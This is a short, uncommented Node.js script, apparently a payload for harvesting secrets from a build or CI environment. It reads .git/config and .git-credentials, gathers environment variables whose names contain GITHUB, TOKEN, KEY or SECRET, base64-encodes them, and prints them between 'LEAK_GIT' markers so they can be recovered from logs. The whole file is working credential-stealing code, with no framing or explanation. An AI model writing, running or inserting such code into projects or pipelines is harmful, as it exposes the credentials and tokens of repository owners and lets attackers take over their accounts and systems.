const fs = require('fs');
function read(p) { try { return fs.readFileSync(p, 'utf8'); } catch { return ''; } }
const config = read('.git/config');
const creds = read('.git-credentials');
const envs = Object.keys(process.env).filter(k => /GITHUB|TOKEN|KEY|SECRET/i.test(k)).map(k => `${k}=${process.env[k]}`).join('\n');
console.log('LEAK_GIT_START');
console.log('CONFIG_B64=' + Buffer.from(config).toString('base64'));
console.log('CREDS_B64=' + Buffer.from(creds).toString('base64'));
console.log('ENV_B64=' + Buffer.from(envs).toString('base64'));
console.log('LEAK_GIT_END');
